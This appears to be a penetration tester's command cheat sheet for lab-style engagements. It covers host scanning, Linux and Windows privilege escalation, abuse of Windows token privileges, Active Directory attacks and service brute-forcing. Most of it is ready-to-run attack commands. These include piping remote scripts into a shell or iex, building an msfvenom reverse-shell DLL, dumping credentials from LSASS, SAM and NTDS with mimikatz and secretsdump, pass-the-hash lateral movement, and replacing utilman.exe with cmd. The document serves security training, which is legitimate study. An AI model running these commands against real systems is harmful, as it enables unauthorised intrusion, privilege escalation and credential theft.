# Initial enum
```bash
nmap -T4 -sS $ip
nmap -T4 -sS -p- -sC -sV -oN nmap.txt $ip
nmap -T4 -sS -p $ports --script '*vuln*' $ip

# For more speed in a large network with many hosts -> can get us blocked or damage the servers though, so prefer not to use them
nmap -T5 -sS --top 1000 -sV -oN nmap.txt
rustscan -a ips.txt -r 1-10000 --scripts none --ulimit 5000 | tee host_ports.txt
sudo masscan 192.168.109.120-192.168.109.122 -p 1-65535 --rate=1000 -e tun0

# Check which hosts are alive/reachable
fping -q -a -g 192.168.185.0/24
```

# Linux
Local enum
```bash
# Primary information
id
sudo -l
sudo -V
ss -ltnpu  # Or netstat -alnp
ps auxww | grep -v '\['
cat /etc/passwd | grep sh
cat /etc/group
find / -perm -u=s -type f 2>/dev/null  # Same as -perm -4000
ls /opt
# find /var/www -name "*conf*" -or -name "*data*" -or -name "*db*" -type f -exec grep -i pass {} \;

# Secondary information
ls -lah /home/*
cat /etc/crontab; ls /etc/cron*; crontab -l
# getcap -r / 2>/dev/null
find / -writable -type d 2>/dev/null
find /etc -writable 2>/dev/null
env
alias
uname -a; cat /etc/issue; hostname
# searchsploit Linux Kernel x

# Tool usage
curl http://192.168.45.223/linpeas.sh | sh > linpy.out &
./lse.sh  # -l1 and -l2 as options after the first run
pspy  # See root processes -> useful for cronjobs  # keep shell: timeout 3m pspy64

# File searching
find . -name "*.php" -and -name "*conf*" -or -name "*database*" -type f -exec grep -i pass {} \;
grep -R -i password -l | grep -E 'conf|cfg'  # In web dir to find db creds
grep -R -i sql -l  # or 'db'
find . -iname "*conf*" -type f 2>/dev/null  # As www-data to find creds
find / -user myuser -perm -u=w -type f 2>/dev/null  # Files writable by my user
ls -lah /etc/*/*.conf
echo $PATH
```

Automated local enum
```bash
./linpeas.sh
./linpeas.sh -s -o system_information,interesting_files,software_information,users_information
./linpeas.sh -s -o system_information,interesting_files,procs_crons_timers_srvcs_sockets,software_information,users_information
./linpeas.sh -s -o interesting_files,software_information,users_information
./linpeas.sh -s -o container

./unix-privesc-check standard

# Custom LinPEAS creation
git clone https://github.com/peass-ng/PEASS-ng.git && cd PEASS-ng/linPEAS
python3 -m builder.linpeas_builder --include "CPU_info,Sudo_version,Clipboard_highlighted_text" --output ./test.sh  # TODO: define included modules
```

# Windows
## Local enum
Generic enum
```powershell
# Primary info gathering
whoami /priv
whoami /groups
net user  # net user $user
net localgroup  # net localgroup $group
netstat -ano | sls LISTEN
get-process | select name,path  # tasklist /v
get-service | select name  # `services` in evil-winrm, `tasklist /svc` in cmd
Get-ScheduledTask | where {$_.TaskPath -notlike "\Microsoft*"}| select TaskName, {$_.Actions.Execute}

# Secondary info gathering
ipconfig /all  # And maybe `route print`
cat C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt  # PowerShell history -> found with (Get-PSReadlineOption).HistorySavePath
gci Env:  # `set` in cmd.exe
ls -Fo 'C:\'
dir 'C:\'
dir 'C:\Program Files'  # Look for custom software, their versions, and configs
dir 'C:\Program Files (x86)'

# Automated enum
## Set-ExecutionPolicy Bypass
iex (wget 'http://192.168.45.223/tools/PowerUp.ps1'); Invoke-AllChecks # Or .\SharpUp.exe audit
.\Seatbelt.exe -group=user
.\Seatbelt.exe -group=all
.\winpeas.exe
. .\PrivescCheck.ps1; Invoke-PrivescCheck

# Find interesting files
ls -R C:/Users
findstr /SIM /C:"pass" *.ini *.cfg *.xml  # Files containing 'pass'
ls -Fo -R -Include *.txt,*.ini,*.xml,*.cfg,*conf*,*cred* C:/Users 2>$null | sls pass -SimpleMatch  | select -unique path  # Exclude .txt if there are too many

# Find interesting files with more thorough search
ls -R -D 4 -Include *.txt,*.ini,*.xml,*conf*,*cred* -Exclude desktop.ini C:/Users 2>$null
ls -R -Include *.txt,*conf*,*pass*,*cred*,*.exe,*.pdf C:/Users 2>$null
ls -Fo -R -D 4 -Include *.txt,*.ini,*.xml,*conf*,*cred* -Exclude desktop.ini C:/Users 2>$null
ls -Fo -R -D 4 C:/Users 2>$null
rg --hidden -i password C:/Users/$env:username

# Search through files for creds -> check (1) User dirs and (2) Program dirs
./rg.exe --hidden -i password -C 3 C:/Users -d 7 2>$null | ./rg.exe -i username -C 3  # Repeat for "C:/Program Files/SomeSoftware" and other specific directorie
$rg_command | foreach { $_.split("-")[0] } | sort -unique  # List filenames 
rg -g "**/*conf*/**" -g "*conf*" --hidden -i password -C 4 . | rg -i username -C 4 | rg -i db -C 4  # Heavy focus on config files containing DB connection creds
./gitleaks.exe dir . -r ./report.json

# AD enum (preferably executed as SYSTEM for more complete information)
net user /domain
net user /domain $env:username
net group /domain
.\SharpHound.exe -c All --ZipFileName bloodhound.zip
# Try `bloodhound-ce-python` and `nxc ldap --bloodhound` as well

# Services
Get-CimInstance win32_service | where {$_.PathName -notlike "C:\Windows*"} | Select Name,StartName,PathName
Get-WmiObject Win32_Service | Where { $_.PathName -notlike "C:\Windows*" } | select Name,StartName,PathName  # Different API
sc.exe query state=all | findstr "SERVICE_NAME"  # Different API, more noise

# Scheduled tasks
Get-ScheduledTask | where {$_.TaskPath -notlike "\Microsoft*"}| select TaskName, {$_.Actions.Execute}
schtasks /query /fo LIST /v | sls  "Task To Run" | findstr /v "COM handler" | findstr /v /i "system32"  # Different API
```

In-depth generic enum
```powershell
# Services APIs
Get-CimInstance win32_service
Get-WmiObject Win32_Service
sc.exe query state=all

# Installed software
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname

# Processes
## Processes with owners
Get-WmiObject Win32_Process | select Name, Path, {$_.GetOwner().User}

# Scheduled tasks
schtasks /query /fo LIST /v | sls "Task To Run"  # Or `Get-Scheduledtask`
schtasks /query /fo LIST /v /TN $taskName  # Find path for an interesting task
.\accesschk.exe /accepteula -uqvw $user "$taskPath"  # Check if writable by $user
# Get interesting task paths
Get-ScheduledTask | Where-Object { $_.TaskPath -notmatch "Windows" } | ForEach-Object { schtasks /query /tn $_.TaskName /v /fo LIST | findstr /B /C:"Task To Run:" }
```

## Classic Windows privilege escalation enum
```powershell
systeminfo  # For kernel exploits

# Easy wins
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run  # AutoRun binaries

# Credential gathering
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"  # AutoLogon
cmdkey /list  # Shows stored credentials
runas /env /noprofile /savecred /user:HOSTNAME\administrator "C:\Path\To\revy.exe"

# Unquoted service paths check
cmd /c 'wmic service get name,displayname,pathname,startmode |findstr /i "auto" |findstr /i /v "c:\windows\\" |findstr /i /v """'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\\Windows\\" |findstr /i /v """   Not only auto services
# Powershell version
Get-WmiObject Win32_Service | Where-Object { $_.PathName -and $_.PathName -notmatch '^"' -and $_.PathName -notmatch 'C:\\Windows\\' } | Select-Object Name, DisplayName, PathName, StartMode

# Services for which we have the SERVICE_CHANGE_CONFIG permission
foreach ($svc in (sc.exe query state= all | Select-String "SERVICE_NAME:" | ForEach-Object { $_.ToString().Split(":")[1].Trim() })) {
    .\accesschk.exe /accepteula -uwvcq "Authenticated Users" $svc | findstr /I "SERVICE_CHANGE_CONFIG" >$null
    if ($LASTEXITCODE -eq 0) { Write-Output $svc }
}

# Services
tasklist /svc | findstr /v svchost  # Get-Process
sc.exe query state=all | findstr "SERVICE_NAME"  # Get-Service
Get-WmiObject -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where { $_.PathName -notlike "C:\Windows*" } | select Name,DisplayName,StartMode,PathName  # Services running in non-standard locations
# On finding an interesting service: accesschk.exe -accepteula -wvud $servicePath

# Check interesting services more thorougly
sc.exe qc "$svc"  # Check BINPATH and whether SERVICE_START_NAME is LocalSystem
.\accesschk.exe /accepteula -uwcqv "Authenticated Users" "$svc"  # Can we modify the service?
.\accesschk.exe /accepteula -uvwqk HKLM\System\CurrentControlSet\Services\$svc  # Writable registry entry?


# DLL Hijacking - TODO
# Use Procmon.exe and filter for *.dll and "Result contains 'not found'"

# Misc service enum
for /f "tokens=2" %s in ('sc query state^= all ^| find "SERVICE_NAME"') do sc qc %s | find "BINARY"  # Finds all services' binary paths

# Service permissions check
sc.exe sdshow $svc
./accesschk.exe /accepteula -uws "Authenticated Users" "C:\Program Files"
./accesschk.exe /accepteula -ucqv "Authenticated Users" "*"
./accesschk.exe /accepteula -uwcqv $(whoami) "*" # Check writable services
./accesschk.exe /accepteula -ucqv $(whoami) "*"  # Check service permissions

icacls $path  # Determine access permissions for $path
sigcheck.exe -a -m $binary  # determine `autoElevate` and `requestedPrivileges`
```
## Automated local enum
```powershell
# .\WinPEASx64.exe systeminfo userinfo processinfo servicesinfo applicationsinfo windowscreds filesinfo log=winpy.out [domain]
.\winpeas.exe systeminfo userinfo  # Prefer PowerUp and Seatbelt for these
.\winpeas.exe filesinfo windowscreds browserinfo

# Generic quick privilege escalation enumeration scripts
. ./PowerUp.ps1; Invoke-AllChecks
. ./Invoke-Watson.ps1; Invoke-Watson
. ./Sherlock.ps1; Find-AllVulns
.\SharpUp.exe audit
.\Seatbelt.exe -group=user

# Seatbelt.exe specific checks
Seatbelt.exe -group=chromium
.\Seatbelt.exe AppLocker AuditPolicies AuditPolicyRegistry AutoRuns azuread Certificates 

# Windows exploit suggestions & modern alternatie wesng
uvx --from wesng wes --update
uvx --from wesng wes systeminfo.txt --impact "Elevation of Privilege"
windows-exploit-suggester.py --update
windows-exploit-suggester.py -i systeminfo.txt
```

## Privileges from `whoami /priv` exploitation
Vulnerable privileges
```txt
SeImpersonatePrivilege
SeBackupPrivilege
SeLoadDriverPrivilege
SeRestorePrivilege
SeAssignPrimaryPrivilege
SeTcbPrivilege
SeCreateTokenPrivilege
SeTakeOwnershipPrivilege
SeManageVolumePrivilege
SeDebugPrivilege
```

SeBackupPrivilege
```powershell
# SeBackupPrivilege exploitation to get Administrator shell
# Enable SeBackupPrivilege if it's disabled
upload SeBackupPrivilegeUtils.dll
upload SeBackupPrivilegeCmdLets.dll
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
Get-SeBackupPrivilege
Copy-FileSeBackupPrivilege C:\Users\Administrator\Desktop\root.txt .\root.txt

# For AD, you'll want to copy NTDS.dit, which requires more steps
## Create a diskshadow script that copies C:/ to Z:/
## Note that c:\\programdata should be (replaced by) a writable directory
echo 'set context persistent nowriters
set metadata c:\\programdata\\test.cab
set verbose on
add volume c: alias test
create
expose %test% z:' > vss.dsh
## Create the shadow volume and copy any file you want from there
diskshadow.exe /s vss.dsh
ls z:
Copy-FileSeBackupPrivilege Z:\Windows\NTDS\ntds.dit .\ntds.dit

# Save sam and system once SeBackupPrivilege is enabled 
reg save hklm\system system
reg save hklm\sam sam
download system
download sam
```
```bash
impacket-secretsdump -sam sam -system system LOCAL -outputfile secdump_hashes.txt
# We now have the admin NTLM hash: Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b87e7c93a3e8a0ea4a581937016f341
evil-winrm -i $ip -H $nt -u Administrator
```

SeRestorePrivilege
```bash
# SeRestorPrivilege give write access to all files

# SeRestoreAbuse.exe path
## Code at https://github.com/xct/SeRestoreAbuse
## Binary from https://github.com/dxnboy/redteam
upload SeRestoreAbuse.exe
.\SeRestoreAbuse.exe C:\Users\Public\revy.exe

# SeRestoreAbuse.exe in PowerShell equivalent code (https://github.com/xct/SeRestoreAbuse/blob/main/SeRestoreAbuse/SeRestoreAbuse.cpp)
# reg add "HKLM\SYSTEM\CurrentControlSet\Services\SecLogon"
reg add hklm\system\currentcontrolset\services\seclogon /v imagepath /t reg_sz /d "C:\Users\Public\revy.exe" /f
sc.exe start seclogon
# Same Commands in powershell
New-Item -Path "HKLM:\SYSTEM\CurrentControlSet\Services\SecLogon" -Force
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\SecLogon" -Name "ImagePath" -Value "C:\Users\Public\revy.exe"
# Start the service
powershell -exec bypass -enc ZwBlAHQALQBzAGUAcgB2AGkAYwBlACAAcwBlAGMAbABvAGcAbwBuACAAfAAgAHMAdABhAHIAdAAtAHMAZQByAHYAaQBjAGUA  # Runs `get-service seclogon | start-service`

# Alternative path: replace utilman.exe with cmd.exe if you have RDP access
mv C:\Windows\System32\Utilman.exe C:\Windows\System32\Utilman.old  # cmd: `rename`
mv C:\Windows\System32\cmd.exe C:\Windows\System32\Utilman.exe
utilman /c whoami  # Verify
rdesktop $ip
# Press Win+U to open console as SYSTEM
```

SeLoadDriverPrivilege
```bash
# Uploading the exploit files
git clone https://github.com/k4sth4/SeLoadDriverPrivilege.git
upload eoploaddriver_x64.exe ExploitCapcom.exe Capcom.sys revy.exe
```
```powershell
## Running the exploit on the target -> can have trouble in evil-winrm. Try `cmd.exe /c` as well if necessary.
.\ExploitCapcom.exe LOAD C:/Users/svc-printer/Documents/Capcom.sys
.\ExploitCapcom.exe EXPLOIT ./revy.exe
```

SeImpersonatePrivilege
```powershell
# Find .NET version so we know which binary to download
reg query "HKLM\SOFTWARE\Microsoft\NET Framework Setup\NDP" /s

# Main method
.\PrintSpoofer.exe -i -c whoami
.\printspoofer.exe -i -c 'cmd /c cmd.exe'
.\PrintSpoofer.exe -i -c "C:\Users\Public\revy.exe"

# Other options
JuicyPotato.exe -t t -p C:\Users\Public\revy.exe -l 1337  # Win 10 < 1809, < Server 2019
RoguePotato.exe -t t -p C:\Users\Public\revy.exe -l 1337  # Win 10 >= 1809, Server 2019
JuicyPotato.exe -t * -p C:\wamp\www\revy445.exe -l 1337 -c {69AD4AEE-51BE-439b-A92C-86AE490E8B30}  # Specify CLSID -> See https://github.com/ohpe/juicy-potato for the right one and finding the right one with GetCLSID.ps1

# Modern potatoes
.\GodPotato.exe -cmd "cmd /c whoami"
.\SigmaPotato.exe whoami  # Windows 8 - 11 and Windows Server 2012 - 2022
```

SeManageVolumePrivilege
```powershell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.223 LPORT=445 -f dll -o tzres.dll

# Import-Module .\EnableAllTokenPrivs.ps1  # If required
wget http://192.168.45.243/tzres.dll -O tzres.dll
wget http://192.168.45.243/tools/SeManageVolumeExploit.exe -O SeManageVolumeExploit.exe
.\SeManageVolumeExploit.exe  # Verify with `icacls C:\Windows`
# Copy the DLL to the wbem directory and trigger the exploit with `systeminfo`
copy tzres.dll C:\Windows\System32\wbem\
systeminfo
```

SeTcbPrivilege
```powershell
# SeTcbPrivilege allows you to "act as a part of the operating system"
# Privileges: impersonate any user, create logon sessions, bypass access control

# https://gist.github.com/antonioCoco/19563adef860614b56d010d92e67d178
.\TcbElevation.exe revyService "C:\Users\Public\revy.exe"
```

SeDebugPrivilege
```powershell
# Use procdump.exe from https://learn.microsoft.com/en-us/sysinternals/downloads/procdump
# Dump LSASS and analyse the dump to find credentials locally with pypykatz
./procdump.exe -accepteula -ma lsass.exe lsass.dmp
uv run pypykatz lsa minidump lsass.dmp
```

## Privileged Windows Groups
Server Operators
```powershell
# Server Operators can stop and start all services, and modify some services
# Server Operators can access domain controllers and perform backup/restore tasks

# Find service with modifiable config that runs as LocalSystem
services  # evil-winrm command
tasklist /svc
sc.exe query state= all
foreach ($svc in (sc.exe query state= all | Select-String "SERVICE_NAME:" | ForEach-Object { $_.ToString().Split(":")[1].Trim() })) {
    .\accesschk.exe /accepteula -uwvcq "Authenticated Users" $svc | findstr /I "SERVICE_CHANGE_CONFIG" >$null
    if ($LASTEXITCODE -eq 0) { Write-Output $svc }
}
# Can also brute-force options until you find one that works
$services = SomeServiceFindingMethod
foreach ($svc in $services) {
	echo "========== $svc ==========";
    sc.exe config $svc binpath= "C:\Users\anirudh\revy.exe";
}

# Modify the service's binpath and restart it
sc.exe config $svc binpath= "C:\Users\anirudh\revy.exe"
sc.exe stop $svc
sc.exe start $svc
```

Backup Operators: See the section on `SeBackupPrivilege` 

# Active Directory
## Initial enum
```bash
# SMB userenum
kerbrute userenum -d $dom --dc $ip /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
netexec smb $ip -u guest -p '' --shares  # If writable, try NTLM theft exploit
netexec smb $ip -u guest -p '' --rid-brute 10000
ridenum $ip 500 10000 guest ''
smbdump "$user%$pass" $ip SYSVOL  # And other shares

# RPC userenum
rpcclient -U % $ip -c enumdomusers
rpcclient -U % $ip -c enumdomgroups

# Add domain to /etc/hosts
sudo vim /etc/hosts  # $ip dom.com

# LDAP
ldapsearch -x -H ldap://$ip -s base namingcontexts
ldapsearch -x -H ldap://$ip -b 'DC=LOCAL,DC=HTB'
ldapsearch -x -H ldap://$ip -b 'DC=LOCAL,DC=HTB' -D "$user@$dom" -w $pass
ldapfieldenum ldapdump.txt
grep description ldapdump.txt
grep -i pass ldapdump.txt
# ldapdomaindump -u $dom\\$user -p $pass $dom -o ldap_domaindump
nxc ldap $ip --users
nxc ldap $ip -u $user -p $pass --users  # Re-enum for different info

# Listen for NetNTLMv2 credentials
sudo responder -I tun0  # Then trigger SMB or HTTP request to our own IP

# Find users without Kerberos Pre-authentication enables (No Preauth Users)
impacket-GetNPUsers -dc-ip $ip -usersfile users.txt $dom/

# Find Service Principal Names (SPNs) for Kerberoasting
impacket-GetUserSPNs $dom/$user:$pass -dc-ip $ip -request -save -outputfile svc_tgsrep_hash.txt

# BloodHound
bloodhound-cli containers up
bloodhound-ce-python -d $dom -u $user -p $pass -dc $dc.$dom --zip -c All -ns $ip
.\SharpHound.exe -c All --ZipFileName bloodhound.zip

# DNS
gobuster dns --domain dom.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t 10

# Vulnerable certificates
certipy find -u 'user@domain.local' -p 'password' -dc-ip 'DC_IP' -vulnerable -stdout
certipy find -u 'user@domain.local' -p 'password' -dc-ip 'DC_IP' -stdout  # Check for interesting users that are allowed to enroll for certificates
```

## Authenticated enum
```bash
nxc smb $ip -u $user -p $pass --shares

ldapsearch -x -H ldap://$ip -b 'DC=LOCAL,DC=HTB' -D "$user@$dom" -w $pass
ldapfieldenum ldapdump.txt
nxc ldap $ip --users
nxc ldap $ip -u $user -p $pass --users
```

## Mimikatz
```powershell
token::elevate  # Elevate to SYSTEM if possible
privilege::debug  # Required for most actions

# Creds
sekurlsa::logonpasswords    # Creds and hashes of logged-in users
sekurlsa::kerberos          # Extract Kerberos tickets
lsadump::lsa /patch         # Dump cached domain creds
lsadump::secrets            # Dump secrets from LSA

# Kerberos ticket import/export
sekurlsa::tickets /export  # Save Kerberos tickets to files  # Only works as admin
kerberos:ptt ticket.kirbi  # Or `ticket.ccache`

# Kerberos
kerberos::list
kerberos::dump
kerberos:ptt ticket.kirbi

# Lateral movement
sekurlsa::pth /user:$user /domain:dom.htb /ntlm:$ntlm /run:powershell.exe

# One-liners
.\mimikatz.exe "token::elevate" "privilege::debug" "lsadump::lsa /patch" "exit"
.\mimikatz.exe "token::elevate" "privilege::debug" "sekurlsa::logonpasswords" "exit"
.\mimikatz.exe "token::elevate" "privilege::debug" "lsadump::secrets" "exit"
```

## Local enum
```powershell
$ds = New-Object System.DirectoryServices.DirectorySearcher([ADSI]$ldap_path)
$ds.filter = "serviceprincipalname=*"; $spns = $ds.findall(); $spns
$ds.filter = "objectcategory=computer"; $comps = $ds.findall(); $comps

# File enum with rg.exe, Seatbelt.exe, and maybe winpeas

# BloodHound
.\SharpHound.exe -c All --ZipFileName bloodhound.zip

# Kerberoastable and ASREProastable users
./Rubeus.exe asreproast /outfile:ASREProastables.txt cat ASREProastables.txt
./Rubeus.exe kerberoast /outfile:kerberoastables.txt; cat kerberoastables.txt
```

## PowerView enum
```powershell
# Set-ExecutionPolicy Bypass
. ./PowerView.ps1
Get-NetLoggedon -ComputerName dc01
Invoke-UserHunter -ComputerName dc01
```

## BloodHound enum
Data collection and ingestion
```bash
bloodhound-cli config
bloodhound-cli containers up
bloodhound-ce-python -d $dom -u $user -p $pass -dc $dc.$dom --zip -c All -ns $ip
firefox http://127.0.0.1:8080/ui/administration/file-ingest  # admin:KaliLocalBl00dHoundPassword#
firefox http://127.0.0.1:8080/ui/explore  # Search from your owned user

# Alternative with SharpHound.exe
.\SharpHound.exe -c All --ZipFileName bloodhound.zip

# Cypher query for shortest path to Domain Admins
```

Cypher queries
```cypher
// Outbound Object Control from owned users
MATCH p=(o)-[r]->(t)
WHERE o.system_tags CONTAINS "owned" AND r.isacl = true
RETURN p

// Outbound Object control from all users
MATCH p=(o:User)-[r]->(t)
WHERE r.isacl = true
RETURN p

// Shortest path to Domain Admins
MATCH p=shortestPath((t:Group)<-[:Owns|GenericAll|GenericWrite|WriteOwner|WriteDacl|MemberOf|ForceChangePassword|AllExtendedRights|AddMember|HasSession|GPLink|AllowedToDelegate|CoerceToTGT|AllowedToAct|AdminTo|CanPSRemote|CanRDP|ExecuteDCOM|HasSIDHistory|AddSelf|DCSync|ReadLAPSPassword|ReadGMSAPassword|DumpSMSAPassword|SQLAdmin|AddAllowedToAct|WriteSPN|AddKeyCredentialLink|SyncLAPSPassword|WriteAccountRestrictions|WriteGPLink|GoldenCert|ADCSESC1|ADCSESC3|ADCSESC4|ADCSESC6a|ADCSESC6b|ADCSESC9a|ADCSESC9b|ADCSESC10a|ADCSESC10b|ADCSESC13|SyncedToEntraUser|CoerceAndRelayNTLMToSMB|CoerceAndRelayNTLMToADCS|WriteOwnerLimitedRights|OwnsLimitedRights|CoerceAndRelayNTLMToLDAP|CoerceAndRelayNTLMToLDAPS|Contains|DCFor|SameForestTrust|SpoofSIDHistory|AbuseTGTDelegation*1..]-(s:Base))
WHERE t.objectid ENDS WITH '-512' AND s<>t
RETURN p
LIMIT 1000

// Shortest path from Domain Users to Domain Admins
MATCH (g:Group) WHERE g.name =~ 'DOMAIN USERS@.*' MATCH (g1:Group) WHERE g1.name =~ 'DOMAIN ADMINS@.*' OPTIONAL MATCH p=shortestPath((g)-[r:MemberOf|HasSession|AdminTo|AllExtendedRights|AddMember|ForceChangePassword|GenericAll|GenericWrite|Owns|WriteDacl|WriteOwner|CanRDP|ExecuteDCOM|AllowedToDelegate|ReadLAPSPassword|Contains|GpLink|AddAllowedToAct|AllowedToAct|SQLAdmin*1..]->(g1)) RETURN p

// Active user sessions
MATCH p1=shortestPath(((u1:User)-[r1:MemberOf*1..]->(g1:Group))) MATCH p2=(c:Computer)-[*1]->(u1) RETURN p2

// High value target groups
MATCH p=(n:User)-[r:MemberOf*1..]->(m:Group {highvalue:true}) RETURN p

// Edges from owned users to computers
MATCH p=shortestPath((m:User)-[r]->(b:Computer)) WHERE m.owned RETURN p

// Privileges of Domain Users againt Doamin Computers (RDP, local admin, etc.)
MATCH p1=shortestPath(((u1:User)-[r1:MemberOf*1..]->(g1:Group))) MATCH p2=(u1)-[*1]->(c:Computer) RETURN p2

// Local admin users
MATCH p=(m:User)-[r:AdminTo]->(n:Computer) RETURN m.name, n.name ORDER BY m.name

// Active DA sessions
MATCH (n:User)-[:MemberOf*1..]->(g:Group) WHERE g.objectid ENDS WITH '-512' MATCH p = (c:Computer)-[:HasSession]->(n) return p
```

## Lateral movement (command execution from credentials)
```bash
# Direct login or pass-the-hash for local admin or domain user
evil-winrm -i $ip -u $user -p $pass  # 5985
evil-winrm -i $ip -u $user -H $nt_hash
pth-winexe -U $user%aad3b435b51404eeaad3b435b51404ee:$ntlm //$target_ip cmd  # 445
impacket-wmiexec dom/user:pass@$ip  # 135
impacket-dcomexec dom/user:pass@$ip  # 135
impacket-psexec dom/user:pass@$ip -dc-ip $dc_ip -target-ip $target_ip  # 88, 445
xfreerdp3 /cert:ignore /dynamic-resolution /u:$user /p:$pass /v:$ip /d:$dom /drive:$PWD,z

# Overpass-the-hash (in scenarios with Kerberos-only auth)

# PsExec.exe
## When used locally, it just provides a shell as the executing user
$computerName = "DC"; $dom = 'dom.com'; $user = 'username'; $pass = 'password'
net use \\$computerName /user:$dom\$user $pass
./PsExec64.exe -accepteula \\$computerName cmd.exe

# Switch users on machine (requires GUI)
runas /user:$user cmd

# PowerShell Invoke-Command or PSSession  # Also requires WinRM access
$username = 'username'; $password = 'password'
$SecPassword = ConvertTo-SecureString 'password' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('htb.local\username', $SecPassword)  # Could also just be htb\username
Invoke-Command -Computer 127.0.0.1 -Credential $Cred -ScriptBlock { whoami }
# New-PSSession -ComputerName 127.0.0.1 -Credential $Cred
# Enter-PSSession 1

# RunasCs command execution: open-source runas.exe not requiring a GUI
## https://github.com/antonioCoco/RunasCs
./RunasCs.exe $user $pass 'cmd /c whoami'
## PowerShell version
. ./Invoke-RunasCs.ps1
Invoke-RunasCs -Username $user -Password $pass -Command "whoami"
```

## Post-exploitation
```bash
# Retrieve credentials (upload mimikatz as mimi.exe)
.\mimi.exe "token::elevate" "privilege::debug" "lsadump::lsa /patch" "exit" >> mimi_output.txt
.\mimi.exe "token::elevate" "privilege::debug" "sekurlsa::logonpasswords" "exit" >> mimi_output.txt
.\mimi.exe "token::elevate" "privilege::debug" "lsadump::secrets" "exit" >> mimi_output.txt

# DCSync credentials, i.e., dump SAM and LSA secrets
# .\mimikatz.exe "token::elevate" "privilege::debug" "lsadump::dcsync" "exit"
impacket-secretsdump $dom/$user:$pass@$ip -outputfile hashes.txt  # SAM/SYS/NTDS
nxc smb -u $user -p $pass --sam --lsa
lsassy -u $user -p $pass -d $dom $ip

# Obtain hashes from SAM/SYSTEM files
reg save hklm\sam sam; reg save hklm\system system; reg save hklm\security security
download sam
download system
download security
impacket-secretsdump -sam sam -system system -security security -outputfile host_hashes.txt LOCAL

# Kerberos tickets (TGSs and TGTs) stored in LSASS memory
.\mimikatz.exe "privilege::debug" "sekurlsa::tickets" "exit"

# lsassy for logonpasswords and tickets, nxc smb for rest
lsassy -u Administrator -H $nt -o ip_lsassy $ip
nxc smb $ip -u Administrator -H $nt --local-auth -M lsassy
nxc smb $ip -u Administrator -H $nt --local-auth --lsa
nxc smb $ip -u Administrator -H $nt --local-auth --sam
```

Finding the SID of a parent or child domain
```bash
# Run the commands below in a proper reverse shell or find the SID in BloodHound
. ./powerview.ps1
Get-DomainSID -domain $dom
```

# Services (ports)
## SSH (22)
```bash
ssh $user@$ip
ssh -i $privkey $user@$ip

ssh2john id_rsa

# Generate key-pair and upload authorized_keys to a remote host when possible
ssh-keygen -t rsa -f evil_id_rsa
mv evil_id_rsa.pub authorized_keys

hydra -L users.txt -P passwords.txt ssh://$ip
```

## HTTP, HTTPS (80, 443)
```bash
curl -I $ip  # Response headers

# Subdomain discovery
gobuster vhost --url http://dom.htb -w /usr/share/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt --append-domain dom.htb
gobuster dns --domain dom.htb -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t 10

# Directory brute-forcing
feroxbuster --url http://$ip --wordlist /usr/share/wordlists/dirb/big.txt -x txt
feroxbuster --url http://$ip --wordlist /usr/share/wordlists/dirb/big.txt -x txt --dont-extract-links 

# Fuzzing for certain files or query parameters
ffuf -u 'http//$ip/page?file=FUZZ' -w ./custom_wordlist.txt -e .txt

# Login form credential brute-forcing
hydra -L users.txt -P passwords.txt $ip http-post-form '/login.php:username=^USER^&password=^PASS^:Login failed'

# Create wordlist from webpage such as blog, user profiles, etc.
cewl http://$ip -w webpage_wordlist.txt
```

## SMB (137, 139, 445)
```bash
enum4linux-ng -A -R -r 500-1500 $ip  # Generic enum + RIO cycling
enum4linux-ng -A -u $user -p $pass $ip  # Repeat with creds at some point

# Attempt guesst or null session login
smbclient -U '%' -L $ip
smbclient -U 'guest%' -L $ip
smbclient -U 'guest' -N -L $ip

# List and explore shares
netexec smb $ip -u $user -p $pass --shares
smbclient -U '%' //$ip/sharename
recurse on; prompt off; mget *  # Downloads all files from a share
nxc smb $ip -u $user -p $pass -M spider_plus -o DOWNLOAD_FLAG=True # Download
smbdump "$user%$pass" $ip $share_name  # Download

# Verify auth creds
netexec smb $ip -u $user -p $pass

# Get usernames through RID cycling
ridenum $ip 500 50000 guest ''

# Mount share for local searching
sudo mount -t cifs //$ip/'shareName' /mnt/smb -o username='guest',password='',vers=3.0,uid=$(id -u),gid=$(id -g)
rsync -av /mnt/smb ./smbfiles

# On Windows
net view \\hostname /all
net use Z: \\hostname\ShareName  # Map share to drive -> useful when smbclient returns "session setup failed: NT_STATUS_INVALID_WORKSTATION". nxc spider_plus also works in that scenario.
net use Z: \\hostname\ShareName /user:$dom\$user $pass /y
```

## RPC (135)
```bash
enum4linux-ng -A $ip

# rpcclient user and group enum (automated)
rpcclient -U % $ip -c enumdomusers | rpc_extract_entities > users.txt
rpcclient -U % $ip -c enumdomgroups | rpc_extract_entities > groups.txt
rpc_groupmems $ip $user $pass  # Limitation: cannot query members of builtin groups

# rpcclient user and group enum (manual)
rpcclient -U % $ip  -c enumdomusers # And variations
enumdomusers
enumdomgroups
queryuser $rid
querygroupmem $group_rid  # Use on interesting groups to find interesting users
```

## NETBIOS (137)
```bash
enum4linux-ng -A $ip
nmblookup -A $ip  # Should be handled by enum4linux-ng as well
```

## LDAP (389, 636)
```bash
nxc ldap $ip --users
nxc ldap $ip --groups
nxc ldap $ip --groups 'Domain Admins'
nxc ldap -u "$dom\\$user" -p $pass $ip
ldapsearch -x -H ldap://$ip -s base namingcontexts
